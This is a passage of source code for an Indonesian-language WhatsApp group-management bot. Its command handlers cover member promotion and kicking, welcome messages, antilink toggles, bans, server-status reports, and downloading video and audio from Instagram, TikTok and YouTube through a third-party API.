      case 'list':
        if (!m.isGroup) return reply('Menu list kusus grup tertentu kak')
        if (db_respon_list.length === 0) return reply(`Belum ada list message di database`)
        if (!isAlreadyResponListGroup(from, db_respon_list)) return reply(`Belum ada list message yang terdaftar di group ini\n\n*Untuk Melihat Fitur Bot Ketik* /help`)
      
        var arr_rows = [];
        for (let x of db_respon_list) {
          if (x.id === from) {
            arr_rows.push({
              title: x.key,
              rowId: x.key
            })
          }
        }
      
        if (arr_rows.length === 0) return reply(`Belum ada list message yang terdaftar di group ini\n\n*Untuk Melihat Fitur Bot Ketik* /help`)
      
        var infoMsg = `*Alternatif jika tombol .list tidak muncul*\n(langsung ketik aja)\n\n╭✄┈⟬ *${groupName}* ⟭\n`;
        for (let row of arr_rows) {
          infoMsg += `┆• ${row.title.toUpperCase()}\n`;
        }
        infoMsg += `╰──────────◇\nJam: ${time2}\nTanggal: ${tanggal}`;
      
        dica.sendMessage(from, {text: infoMsg})
        break;
        case 'additem': case 'addlist':
          if (!m.isGroup) return reply(mess.group)
          if (!isAdmins && !itsMeDica) return reply(mess.admin)
          var args1 = text.split("@")[0]
          var args2 = text.split("@")[1]
          if (!text.includes("@")) return dica.sendMessage(from, {text: `Gunakan dengan cara ${prefix+command} *key@response*\n\n_Contoh_\n\n${prefix+command} tes@apa`}, {quoted: m})
          if (isAlreadyResponList(from, args1.toLowerCase(), db_respon_list)) return reply(`List respon dengan key : *${args1}* sudah ada di group ini.`)
          if (isImage || isQuotedImage) {
          let media = await dica.downloadAndSaveMediaMessage(quoted, `./image/${m.sender}`)
          let kilaa = await TelegraPh(media)
          addResponList(from, args1.toLowerCase(), args2, true, kilaa, db_respon_list)
          reply(`Berhasil menambah List menu *${args1}*`)
          if (fs.existsSync(media)) fs.unlinkSync(media)
          } else {
          addResponList(from, args1.toLowerCase(), args2, false, '-', db_respon_list)
          reply(`Berhasil menambah List menu : *${args1}*`)
          }
          break
          case 'delitem': case 'dellist':
          if (!m.isGroup) return reply(mess.group)
          if (!isAdmins && !itsMeDica) return reply(mess.admin)
          if (db_respon_list.length === 0) return reply(`Belum ada list message di database`)
          if (!text) return reply(`Gunakan dengan cara ${prefix+command} *key*\n\n_Contoh_\n\n${prefix+command} hello`)
          if (!isAlreadyResponList(from, text.toLowerCase(), db_respon_list)) return reply(`List respon dengan key *${q}* tidak ada di database!`)
          delResponList(from, text.toLowerCase(), db_respon_list)
          reply(`Sukses delete list message dengan key *${text}*`)
          break
          case 'update': case 'updatelist': 
          if (!m.isGroup) return reply(mess.group)
          if (!isAdmins && !itsMeDica) return reply(mess.admin)
          var args1 = text.split("@")[0]
          var args2 = text.split("@")[1]
          if (!text.includes("@")) return reply(`Gunakan dengan cara #${command} *key@response*\n\n_Contoh_\n\n#${command} tes@apa`)
          if (!isAlreadyResponListGroup(from, db_respon_list)) return reply(`Maaf, untuk key *${args1}* belum terdaftar di group ini`)
          if (isImage || isQuotedImage) {
          let media = await dica.downloadAndSaveMediaMessage(quoted, `./image/${m.sender}`)
          let kila = await TelegraPh(media)
          updateResponList(from, args1.toLowerCase(), args2, true, kila, db_respon_list)
          reply(`Berhasil Update List menu *${args1}*`)
          if (fs.existsSync(media)) fs.unlinkSync(media)
          } else { updateResponList(from, args1.toLowerCase(), args2, false, '-', db_respon_list)
          reply(`Berhasil update List menu : *${args1}*`)
          }
          break
          case 'jadian': {
if (!m.isGroup) return reply(mess.group)
let member = participants.map(u => u.id)
let orang = member[Math.floor(Math.random() * member.length)]
let jodoh = member[Math.floor(Math.random() * member.length)]
let jawab = `Ciee yang Jadian💖 Jangan lupa pajak jadiannya🐤

@${orang.split('@')[0]} ❤️ @${jodoh.split('@')[0]}`
let menst = [orang, jodoh]
await dica.sendMessage(from, {text: jawab, mentions: menst})
}
break
case 'jodohku': {
if (!m.isGroup) return reply(mess.group)
let member = participants.map(u => u.id)
let me = m.sender
let jodoh = member[Math.floor(Math.random() * member.length)]
let jawab = `👫Jodoh mu adalah

@${me.split('@')[0]} ❤️ @${jodoh.split('@')[0]}`
let ments = [me, jodoh]
await dica.sendMessage (from, {text: jawab, mentions: ments})
}
break
            case 'promote':
if (!m.isGroup) return reply('Fitur Khusus Group!')
                if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
                if (!isBotAdmins) return reply("Bot harus menjadi admin")
              if (mentionUser.length !== 0) {
dica.groupParticipantsUpdate(from, [mentionUser[0]], "promote") 
.then( res => { mentions(`Sukses menjadikan @${mentionUser[0].split("@")[0]} sebagai admin`, [mentionUser[0]], true) })
.catch(() => reply(mess.error))
} else if ( Input ) {
dica.groupParticipantsUpdate(from, [Input], "promote")
.then( res => { mentions(`Sukses menjadikan @${Input.m.sender.split("@")[0]} sebagai admin`, [Input], true) })
.catch(() => reply(mess.error))
reply(`Tag atau balas reply orang yang ingin dijadikan admin`)
}
break

case 'demote':
if (!m.isGroup) return reply('Fitur Khusus Group!')
                if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
                if (!isBotAdmins) return reply("Bot harus menjadi admin")
if (mentionUser.length !== 0) {
dica.groupParticipantsUpdate(from, [mentionUser[0]], "demote")
.then( res => { mentions(`Sukses menjadikan @${mentionUser[0].split("@")[0]} sebagai member biasa`, [mentionUser[0]], true) })
.catch(() => reply(mess.error))
} else if (Input) {
dica.groupParticipantsUpdate(from, [Input], "demote")
.then( res => { mentions(`Sukses menjadikan @${Input.m.sender.split("@")[0]} sebagai member biasa`, [Input], true) })
.catch(() => reply(mess.error))
} else {
reply(`Tag atau reply orang yang ingin dijadikan member biasa\n\n*Contoh:*\n${prefix+command} @tag`)
}
break
  case 'leave':
if (!itsMeDica ) return reply(mess.owner)
if (!m.isGroup) return reply(mess.group)
reply('bye')
sleep(2000)
dica.groupLeave(from)
break
case 'revoke':
if (!m.isGroup) return reply(mess.group)
                if (!isAdmins && !itsMeDica) return reply(mess.admin)
await dica.groupRevokeInvite(from)
.then( res => {
reply(`Sukses menyetel tautan undangan grup ini`)
}).catch(() => reply(mess.error))
break
case 'setppgrup': case 'setppgc':
if (!m.isGroup) return reply('Fitur Khusus Group!')
                if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
                if (!isBotAdmins) return reply("Bot harus menjadi admin")
if (!isImage && !isQuotedImage) return reply(`Kirim gambar dengan caption *#setppgc* atau reply gambar yang sudah dikirim dengan caption *#setppgc*`)
var media = await dica.downloadAndSaveMediaMessage(quoted,`./image/${m.sender.split('@')[0]}`)
//var media = `./image/${m.sender.split('@')[0]}.jpg`
await dica.updateProfilePicture(from, { url: media })
await sleep(2000)
reply('Sukses mengganti foto profile group')
fs.unlinkSync(media)
break
case 'setnamegrup': case 'setnamegc':
if (!m.isGroup) return reply('Fitur Khusus Group!')
                if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
                if (!isBotAdmins) return reply("Bot harus menjadi admin")
if (!text) return reply(`Kirim perintah #${command} teks`)
await dica.groupUpdateSubject(from, text)
.then( res => {
reply(`Sukses`)
}).catch(() => reply(mess.error))
break
case 'setdesc': case 'setdescription':
if (!m.isGroup) return reply('Fitur Khusus Group!')
                if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
                if (!isBotAdmins) return reply("Bot harus menjadi admin")
if (!text) return reply(`Kirim perintah ${command} teks`)
await dica.groupUpdateDescription(from, text)
.then( res => {
reply(`Sukses`)
}).catch(() => reply(mess.error))
break
        
           case 'getip': {
            if (!itsMeDica) throw mess.owner
                m.reply("My public IP address is: " + ipserver);
              }
          break;
          case 'ping': case 'botstatus': case 'statusbot': {
            if (!itsMeDica) throw mess.owner
            const used = process.memoryUsage()
            const cpus = os.cpus().map(cpu => {
                cpu.total = Object.keys(cpu.times).reduce((last, type) => last + cpu.times[type], 0)
          return cpu
            })
            const cpu = cpus.reduce((last, cpu, _, { length }) => {
                last.total += cpu.total
                last.speed += cpu.speed / length
                last.times.user += cpu.times.user
                last.times.nice += cpu.times.nice
                last.times.sys += cpu.times.sys
                last.times.idle += cpu.times.idle
                last.times.irq += cpu.times.irq
                return last
            }, {
                speed: 0,
                total: 0,
                times: {
              user: 0,
              nice: 0,
              sys: 0,
              idle: 0,
              irq: 0
            }
            })
            let timestamp = speed()
            let latensi = speed() - timestamp
            neww = performance.now()
            oldd = performance.now()
            respon = `
Kecepatan Respon ${latensi.toFixed(4)} _Second_ \n ${oldd - neww} _miliseconds_\n\nRuntime : ${runtime(process.uptime())}
💻 Info Server
RAM: ${formatp(os.totalmem() - os.freemem())} / ${formatp(os.totalmem())}
_NodeJS Memory Usaage_
${Object.keys(used).map((key, _, arr) => `${key.padEnd(Math.max(...arr.map(v=>v.length)),' ')}: ${formatp(used[key])}`).join('\n')}
${cpus[0] ? `_Total CPU Usage_
${cpus[0].model.trim()} (${cpu.speed} MHZ)\n${Object.keys(cpu.times).map(type => `- *${(type + '*').padEnd(6)}: ${(100 * cpu.times[type] / cpu.total).toFixed(2)}%`).join('\n')}
_CPU Core(s) Usage (${cpus.length} Core CPU)_
${cpus.map((cpu, i) => `${i + 1}. ${cpu.model.trim()} (${cpu.speed} MHZ)\n${Object.keys(cpu.times).map(type => `- *${(type + '*').padEnd(6)}: ${(100 * cpu.times[type] / cpu.total).toFixed(2)}%`).join('\n')}`).join('\n\n')}` : ''}
            `.trim()
            m.reply(respon)
        }
        break;
        
          case 'ban':
        if (!text) throw `Example : ${prefix + command} 62xxxxxxxxxxx`
		    if (!itsMeDica) throw mess.owner
		    bnnd = `${args[0].replace('@', '')}@s.whatsapp.net`
        ban.push(bnnd)
		    fs.writeFileSync('./src/banned.json', JSON.stringify(ban))
		    m.reply(`${bnnd}`)
        break;
        case 'unban':
        if (!text) throw `Example : ${prefix + command} 62xxxxxxxxxxx`
		    if (!itsMeDica) throw mess.owner
		    bnnd = `${args[0].replace('@', '')}@s.whatsapp.net`
        unp = ban.indexOf(bnnd)
        ban.splice(unp, 1)
		    fs.writeFileSync('./src/banned.json', JSON.stringify(ban))
		    m.reply(`${bnnd}`)
        break;
        case 'listban': case 'lisbanned':
          if (!itsMeDica) throw mess.owner
          teks = '*List Banned*\n\n'
          for (let medog of ban) {
            teks += `- ${medog}\n`
          }
          teks += `\n*Total Banned : ${ban.length}*`
          dica.sendMessage(m.chat, { text: teks.trim() }, 'extendedTextMessage', { quoted: m, contextInfo: { "mentionedJid": ban } })
        break;
              
case 'kick':
		if (!m.isGroup) throw mess.group
    	if (!isBotAdmins) throw mess.botAdmin
    	if (!isAdmins) throw mess.admin
      
            var number;
			if (mentionUser.length !== 0) {
                number = mentionUser[0]
                dica.groupParticipantsUpdate(from, [number], "remove")
                reply('Succes')
              } else if (m.isQuotedMsg) {
                number = m.quotedMsg.sender
                dica.groupParticipantsUpdate(from, [number], "remove")
                reply('Succes')
            } else {
                m.reply(`Tag atau balas pesan orang yang ingin dikeluarkan dari grup`)
            }              
    break;
case 'add': {
      if (isBanned) return m.reply(`*You Have Been Banned*`)
      if (!m.isGroup) throw mess.group
      if (!isBotAdmins) throw mess.botAdmin
      if (!isAdmins) throw mess.admin
      let users = m.mentionedJid[0] ? m.mentionedJid : m.quoted ? [m.quoted.sender] : [text.replace(/[^0-9]/g, '')+'@s.whatsapp.net']
      await dica.groupParticipantsUpdate(m.chat, users, 'add').then((res) => m.reply("Done")).catch((err) => m.reply("Ga bisa uy"))
}
    break;
              case 'delete': case 'del': {
if (!m.isGroup) return reply(mess.group)
if (!isAdmins && !itsMeDica) return reply(mess.admin)
if (!m.quoted) return 
dica.sendMessage(m.chat, { delete: { remoteJid: m.chat, Input: true, id: m.quoted.id, participant: m.quoted.sender } })
}
break;
case 'welcome': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!isAdmins) return reply('Fitur Khusus admin!')
  if (args[0] === "on") {
      if (isWelcome) return reply(`Udah on`)
      _welcome.push(m.chat)
      fs.writeFileSync('./src/welcome.json', JSON.stringify(_welcome, null, 2))
      reply('Sukses mengaktifkan welcome di grup ini')
  }
  else if (args[0] === "off") {
      if (!isWelcome) return reply(`Udah off`)
      let anu = _welcome.indexOf(m.chat)
      _welcome.splice(anu, 1)
      fs.writeFileSync('./src/welcome.json', JSON.stringify(_welcome, null, 2))
      reply('Sukses menonaktifkan welcome di grup ini')
  }
  else {
      reply(`Kirim perintah ${prefix + command} on/off\n\nContoh: ${prefix + command} on`)
  }
}
break
case 'left':
case 'goodbye': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!isAdmins) return reply('Fitur Khusus admin!')
  if (args[0] === "on") {
      if (isLeft) return reply(`Udah on`)
      _left.push(m.chat)
      fs.writeFileSync('./src/left.json', JSON.stringify(_left, null, 2))
      reply('Sukses mengaktifkan goodbye di grup ini')
  }
  else if (args[0] === "off") {
      if (!isLeft) return reply(`Udah off`)
      let anu = _left.indexOf(m.chat)
      _left.splice(anu, 1)
      fs.writeFileSync('./src/welcome.json', JSON.stringify(_left, null, 2))
      reply('Sukses menonaktifkan goodbye di grup ini')
  }
  else {
      reply(`Kirim perintah ${prefix + command} on/off\n\nContoh: ${prefix + command} on`)
  }
}
break
case 'antilink': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!isAdmins && !itsMeDica) return reply('Fitur Khusus admin!')
  if (!isBotAdmins) return reply("Bot harus menjadi admin")
  if (args[0] === "on") {
      if (isAntiLink) return reply(`Udah aktif`)
      antilink.push(m.chat)
      fs.writeFileSync('./src/antilink.json', JSON.stringify(antilink, null, 2))
      reply('Successfully Activate Antilink In This Group')
  }
  else if (args[0] === "off") {
      if (!isAntiLink) return reply(`Udah nonaktif`)
      let anu = antilink.indexOf(m.chat)
      antilink.splice(anu, 1)
      fs.writeFileSync('./src/antilink.json', JSON.stringify(antilink, null, 2))
      reply('Successfully Disabling Antilink In This Group')
  }
  else {
      reply(`Kirim perintah ${prefix + command} on/off\n\nContoh: ${prefix + command} on`)
  }

}
break
case 'setwelcome': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!text) return reply(`Kirim perintah: ${command} *teks_welcome*\n\n_Contoh_\n\n${command} Halo @user, Selamat datang di @group`)
  if (isSetWelcome(m.chat, set_welcome_db)) return reply(`Set welcome already active`)
  addSetWelcome(text, m.chat, set_welcome_db)
  reply(`Successfully set welcome!`)
}
break
case 'changewelcome': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!text) return reply(`Kirim perintah: ${command} *teks_welcome*\n\n_Contoh_\n\n${command} Halo @user, Selamat datang di @group`)
  if (isSetWelcome(m.chat, set_welcome_db)) {
      changeSetWelcome(q, m.chat, set_welcome_db)
      reply(`Sukses change set welcome teks!`)
  }
  else {
      addSetWelcome(q, m.chat, set_welcome_db)
      reply(`Sukses change set welcome teks!`)
  }
}
break
case 'delsetwelcome': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!isSetWelcome(m.chat, set_welcome_db)) return reply(`Belum ada set welcome di sini..`)
  removeSetWelcome(m.chat, set_welcome_db)
  reply(`Sukses delete set welcome`)
}
break
case 'setleft': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!text) return reply(`Kirim perintah: ${prefix + command} *teks_left*\n\n_Contoh_\n\n${prefix + command} Halo @user, Selamat tinggal dari @group`)
  if (isSetLeft(m.chat, set_left_db)) return reply(`Set left already active`)
  addSetLeft(q, m.chat, set_left_db)
  reply(`Successfully set left!`)
}
break
case 'changeleft': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!text) return reply(`Kirim perintah: ${prefix + command} *teks_left*\n\n_Contoh_\n\n${prefix + command} Halo @user, Selamat tinggal dari @group`)
  if (isSetLeft(m.chat, set_left_db)) {
      changeSetLeft(q, m.chat, set_left_db)
      reply(`Sukses change set left teks!`)
  }
  else {
      addSetLeft(q, m.chat, set_left_db)
      reply(`Sukses change set left teks!`)
  }
}
break
case 'delsetleft': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!itsMeDica && !isAdmins) return reply('Fitur Khusus owner!')
  if (!isSetLeft(m.chat, set_left_db)) return reply(`Belum ada set left di sini..`)
  removeSetLeft(m.chat, set_left_db)
  reply(`Sukses delete set left`)
}
break
case 'antiwame': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!isAdmins) return reply('Fitur Khusus admin!')
  if (!isBotAdmins) return reply("Jadikan bot sebagai admin terlebih dahulu")
  if (args[0] === "on") {
      if (isAntiWame) return reply(`Udah aktif`)
      antiwame.push(m.chat)
      fs.writeFileSync('./src/antiwame.json', JSON.stringify(antiwame, null, 2))
      reply('Successfully Activate Antiwame In This Group')
  }
  else if (args[0] === "off") {
      if (!isAntiWame) return reply(`Udah nonaktif`)
      let anu = antiwame.indexOf(m.chat)
      antiwame.splice(anu, 1)
      fs.writeFileSync('./src/antiwame.json', JSON.stringify(antiwame, null, 2))
      reply('Successfully Disabling Antiwame In This Group')
  }
  else {
      reply(`Kirim perintah ${prefix + command} on/off\n\nContoh: ${prefix + command} on`)
  }
}
break
case 'antiwame2': {
  if (!m.isGroup) return reply('Fitur Khusus Group!')
  if (!isAdmins) return reply('Fitur Khusus admin!')
  if (!isBotAdmins) return reply("Jadikan bot sebagai admin terlebih dahulu")
  if (args[0] === "on") {
      if (isAntiWame2) return reply(`Udah aktif`)
      antiwame2.push(m.chat)
      fs.writeFileSync('./src/antiwame2.json', JSON.stringify(antiwame2, null, 2))
      reply('Successfully Activate antiwame2 In This Group')
  }
  else if (args[0] === "off") {
      if (!isAntiWame2) return reply(`Udah nonaktif`)
      let anu = antiwame2.indexOf(m.chat)
      antiwame2.splice(anu, 1)
      fs.writeFileSync('./src/antiwame2.json', JSON.stringify(antiwame2, null, 2))
      reply('Successfully Disabling antiwame2 In This Group')
  }
  else {
      reply(`Kirim perintah ${prefix + command} on/off\n\nContoh: ${prefix + command} on`)
  }
}
break
            
                    case 'open': case 'buka':
           if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
            dica.groupSettingUpdate(from, 'not_announcement')
            let opengc = `O━• *Group Open* •━O

📜 *Group Telah Di Buka Oleh Admin* @${sender.split("@")[0]}

\`\`\`🎊 Group Open
📆 ${tanggal}
⏰ ${time2}\`\`\`

━O━O━••••••••••••━O━O━`
            mentions(opengc, [sender], true)
			break

        case 'close': case 'tutup':
            if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
		    dica.groupSettingUpdate(from, 'announcement')
			let closegc = `O━• *Group Close* •━O

📜 *Group Telah Di Tutup Oleh Admin* @${sender.split("@")[0]}

\`\`\`🎊 Group Tutup
📆 ${tanggal}
⏰ ${time2}\`\`\`

━O━O━••••••••••••━O━O━`
            mentions(closegc, [sender], true)
		    break
            
case "hidetag": case "h": {
if (!m.isGroup) return reply(mess.group)
if (!isAdmins) return reply(mess.admin)
dica.sendMessage(m.chat, { text : q ? q : '' , mentions: participants.map(a => a.id)}, { quoted: m })
}
break;  
case 'setbot':
            if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
            if (!q) return reply(`*Ini Hanya Contoh*\n${prefix}setbot Halo Silahkan Ketik #menu Untuk Melihat List Di Group Ini`)
            if (isSetBot(from, set_bot)) return reply(`Sudah Ada Setbot Sebelumnya`)
            //addCountCmd(`${prefix}setbot`, sender, _cmd)
            addSetBot(q, from, set_bot)
            reply(`Sukses Respon Bot!`)
            break
        case 'changebot': case 'updatesetbot': case 'upsetbot':
            if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
            if (!q) return reply(`*Ini Hanya Contoh*\n${prefix}updatesetbot Hai Kak Silahkan Ketik #menu Untuk Melihat List`)
            
            if (isSetBot(from, set_bot)) {
                changeSetBot(q, from, set_bot)
                reply(`Sukses Update Respon Bot`)
            } else {
                addSetBot(q, from, set_bot)
                reply(`Sukses Update Respon Bot`)
            }
            break
        case 'delsetbot': case 'delsetb':
            if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
            if (!isSetBot(from, set_bot)) return reply(`Belum ada setbot di sini..`)
            
            removeSetBot(from, set_bot)
            reply(`Sukses Delete Respon Bot`)
            break
            case 'jeda': {
            if (!m.isGroup) return reply(mess.group)
      if (!isAdmins) return reply(mess.admin)
      if (!isBotAdmins) return reply(mess.botAdmin)
            if (!args[0]) return reply(`kirim ${command} waktu\nContoh: ${command} 30m\n\nlist waktu:\ns = detik\nm = menit\nh = jam\nd = hari`)
            opengc[from] = { id: from, time: Date.now() + toMS(args[0]) }
            fs.writeFileSync('./src/opengc.json', JSON.stringify(opengc))
            dica.groupSettingUpdate(from, "announcement")
            .then((res) => reply(`Jeda Dulu Ya Group Akan Di Buka Dalam ${args[0]} Lagi`))
            .catch((err) => reply('Error'))
            }
            break
//✄┈┈┈⟬ *DOWNLOADER* ⟭ •
            case 'igdl': {
            	if (isBanned) return m.reply(`*You Have Been Banned*`)
        if (!args[0]) return reply(`Kirim perintah:\n${prefix+command} link Instagram video/reels\n\nContoh penggunaan:\n${prefix+command} https://www.instagram.com/reel/Clclas0jHHD/?igshid=MzRlODBiNWFlZA==`);
if (!isUrl(args[0])) return reply(`Kirim perintah:\n${prefix+command} link Instagram video/reels\n\nContoh penggunaan:\n${prefix+command} https://www.instagram.com/reel/Clclas0jHHD/?igshid=MzRlODBiNWFlZA==`);
reply(mess.wait);
const instagramURL = args[0];

axios.get(`https://api.lolhuman.xyz/api/instagram?apikey=${global.lolkey}&url=${encodeURIComponent(instagramURL)}`)
  .then(response => {
    const result = response.data.result;
    const videoURL = result[0];
    const imageURL = result[1];

    let buttonMessage = {
      video: {
        url: videoURL
      },
      caption: "NIH HASILNYA!\n" + text,
    };

    dica.sendMessage(from, buttonMessage, { quoted: m });
  })
  .catch(error => {
    console.log(error);
    reply("Terjadi kesalahan saat mengambil hasil dari link Instagram tersebut.");
  });
  
                                }
            break
case 'ttdl':{
	if (isBanned) return m.reply(`*You Have Been Banned*`)
	if (!text) return reply('Link nya mana?')
const apiUrl = `https://api.lolhuman.xyz/api/tiktok?apikey=${global.lolkey}&url=${encodeURIComponent(args[0])}`;
reply(mess.wait)
axios.get(apiUrl)
  .then((response) => {
    if (response.status === 200) {
      const data = response.data;
     const NIH =  `*Judul:* ${data.result.title}
*Durasi:* ${data.result.duration} detik
*Penulis:* ${data.result.author.username}
*Putar:* ${data.result.statistic.play_count}
*Suka:* ${data.result.statistic.like_count}
*Bagikan:* ${data.result.statistic.share_count}
*Komentar:* ${data.result.statistic.comment_count}`

let buttonMessage = {
      video: {
        url: data.result.link
      },
      caption: NIH,
    };
    dica.sendMessage(from, buttonMessage, { quoted: m });
    } else {
      reply(`Gagal mengambil data:\n ${response.status}, \n${response.statusText}`);
    }
  })
  .catch((error) => {
    console.error('Terjadi kesalahan:', error);
    reply(`*Terjadi kesalahan:* Video tidak di temukan `);
  });
	}
	break
case 'ttvn': {
      if (isBanned) return m.reply(`*You Have Been Banned*`)
      if (!text) throw `Example : ${prefix + command} + url`
const apiUrl = `https://api.lolhuman.xyz/api/tiktokmusic?apikey=${global.lolkey}&url=${encodeURIComponent(args[0])}`;
axios.get(apiUrl)
  .then((response) => {
    if (response.status === 200) {
      const data = response.data;
      if (data.result) {
        const musicUrl = data.result;
        dica.sendMessage(m.chat, {audio: { url: `${musicUrl}` }, mimetype: 'audio/mpeg', ptt: true}, { quoted : m })
      } else {
        reply('Musik TikTok tidak ditemukan.');
      }
    } else {
      console.log('Gagal mengambil data:', response.status, response.statusText);
      reply('Gagal mengambil data:')
    }
  })
  .catch((error) => {
    console.error('Terjadi kesalahan:', error);
  });
     }
    break;
case 'ttmp3': {
      if (isBanned) return m.reply(`*You Have Been Banned*`)
      if (!text) throw `Example : ${prefix + command} + url`
const apiUrl = `https://api.lolhuman.xyz/api/tiktokmusic?apikey=${global.lolkey}&url=${encodeURIComponent(args[0])}`;
reply(mess.wait)
axios.get(apiUrl)
  .then((response) => {
    if (response.status === 200) {
      const data = response.data;
      if (data.result) {
        const musicUrl = data.result;
        dica.sendMessage(m.chat, {audio: { url: `${musicUrl}` }, mimetype: 'audio/mpeg'}, { quoted : m })
      } else {
        reply('Musik TikTok tidak ditemukan.');
      }
    } else {
      console.log('Gagal mengambil data:', response.status, response.statusText);
      reply('Gagal mengambil data:')
    }
  })
  .catch((error) => {
    console.error('Terjadi kesalahan:', error);
  });
     }
    break;
    
    case 'ytdl': case 'ytmp4': {
  if (isBanned) return m.reply(`*You Have Been Banned*`)
  if (!text) throw `Example : ${prefix + command} + url`
  const apiUrl = `https://api.lolhuman.xyz/api/ytvideo?apikey=${global.lolkey}&url=${encodeURIComponent(text)}`;
  reply(mess.wait)
  axios.get(apiUrl)
    .then((response) => {
      if (response.status === 200) {
        const data = response.data;
        if (data.result) {
          const videoInfo = data.result;
          const teks = `*Judul Video:* ${videoInfo.title}
*Uploader:* ${videoInfo.uploader}
*Channel:* ${videoInfo.channel}
*Durasi:* ${videoInfo.duration}
*Jumlah View:* ${toRupiah(videoInfo.view)}

*Tipe Video:* ${videoInfo.link.type}
*Resolusi:* ${videoInfo.link.resolution}
Ukuran: ${videoInfo.link.size}


_*Mohon bersabar Video sedang di kirim*_`
reply(teks)
          if (videoInfo.link && videoInfo.link.link) {
            let buttonMessage = {
              video: {
                url: videoInfo.link.link
              },
              caption: 'Done',
            };
            dica.sendMessage(from, buttonMessage, { quoted: m });
          } else {
            reply('Tidak ada tautan video.');
          }
        } else {
          reply('Video YouTube tidak ditemukan.');
        }
      } else {
        console.log('Gagal mengambil data:', response.status, response.statusText);
        reply('Gagal mengambil data:')
      }
    })
    .catch((error) => {
      console.error('Terjadi kesalahan:', error);
    });
}
break;
case 'ytmp3':{
	if (isBanned) return m.reply(`*You Have Been Banned*`)
  if (!text) throw `Example : ${prefix + command} + url`
const apiUrl = `https://api.lolhuman.xyz/api/ytaudio?apikey=${global.lolkey}&url=${encodeURIComponent(text)}`;
  reply(mess.wait)
axios.get(apiUrl)
  .then((response) => {
    if (response.status === 200) {
      const data = response.data;
      if (data.result) {
        const audioInfo = data.result;
        dica.sendMessage(m.chat, {audio: { url: `${audioInfo.link.link}` }, mimetype: 'audio/mpeg'}, { quoted : m })
      } else {
        reply('Audio YouTube tidak ditemukan.');
      }
    } else {
      console.log('Gagal mengambil data:', response.status, response.statusText);
      reply('Gagal mengambil data')
    }
  })
  .catch((error) => {
    console.error('Terjadi kesalahan:', error);
  });
  
	}
	break
    
//✄┈┈┈⟬ *CONVERT* ⟭ • 
case 'sticker': case 's': case 'stickergif': 
        if (isBanned) return m.reply(`*You Have Been Banned*`)
        {
          if (/image/.test(mime)) {
          m.reply(mess.wait)
               let media = await dica.downloadMediaMessage(qmsg)
               let encmedia = await dica.sendImageAsSticker(m.chat, media, m, { packname: global.packname, author: global.author })
               await fs.unlinkSync(encmedia)
           } else if (/video/.test(mime)) {
           m.reply(mess.wait)
               if (qmsg.seconds > 11) return m.reply('Maksimal 10 detik!')
               let media = await dica.downloadMediaMessage(qmsg)
               let encmedia = await dica.sendVideoAsSticker(m.chat, media, m, { packname: global.packname, author: global.author })
               await fs.unlinkSync(encmedia)
           } else {
               m.reply(`Kirim/reply gambar/video/gif dengan caption ${prefix + command}\nDurasi Video/Gif 1-9 Detik`)
               }
           }
           break;
           case 'qc':
            var atas = text.includes('|') ? text.split('|')[0] || `-` : `${pushname}`
            var bawah = text.includes('|') ? text.split('|')[1] || '-' : text
            
            if (isImage || isQuotedImage) {
              try {
                if (args.length < 0) return reply(`Kirim perintah ${command} teks name|teks chat`)
                
                reply(mess.wait)
                var media = await dica.downloadAndSaveMediaMessage(quoted, `./image/${m.sender+Date.now()}.jpg`)
                var media_url = await TelegraPh(media)
                var meme_url = `https://api.lolhuman.xyz/api/bubblechat?apikey=${global.lolkey}&avatar=${media_url}&name=${encodeURIComponent(atas)}&text=${encodeURIComponent(bawah)}`
                
                await dica.sendImageAsSticker(m.chat, meme_url, m, {
                  packname: global.packname,
                  author: global.author
                })
                fs.unlinkSync(media)
              } catch (e) {
                reply(mess.error)
              }
            } else if (isQuotedSticker) {
              try {
                if (args.length < 0) return reply(`Kirim perintah ${command} teks atas|teks bawah`)
                
                reply(mess.wait)
                var media = await dica.downloadAndSaveMediaMessage(quoted, `./temp/${m.sender+Date.now()}.webp`)
                var media_url = await TelegraPh(media)
                var meme_url = `https://api.lolhuman.xyz/api/bubblechat?apikey=${global.lolkey}&avatar=${media_url}&name=${encodeURIComponent(atas)}&text=${encodeURIComponent(bawah)}`
                
                await dica.sendImageAsSticker(m.chat, meme_url, m, {
                  packname: global.packname,
                  author: global.author
                })
                fs.unlinkSync(media)
              } catch (err) {
                reply(mess.error)
              }
            } else {
              let ppuser = 'https://telegra.ph/file/c3f3d2c2548cbefef1604.jpg';

              const userProfileUrl = await dica.profilePictureUrl(m.sender, 'image');
              if (userProfileUrl) {
                  ppuser = userProfileUrl;
                }

          
              let hmm = await getBuffer(ppuser)
              let ff = await './image/ppuser-1.png'
              await fs.writeFileSync(ff, hmm)
              let pp_user = "https://telegra.ph/file/0d50687b197cac991115e.jpg";

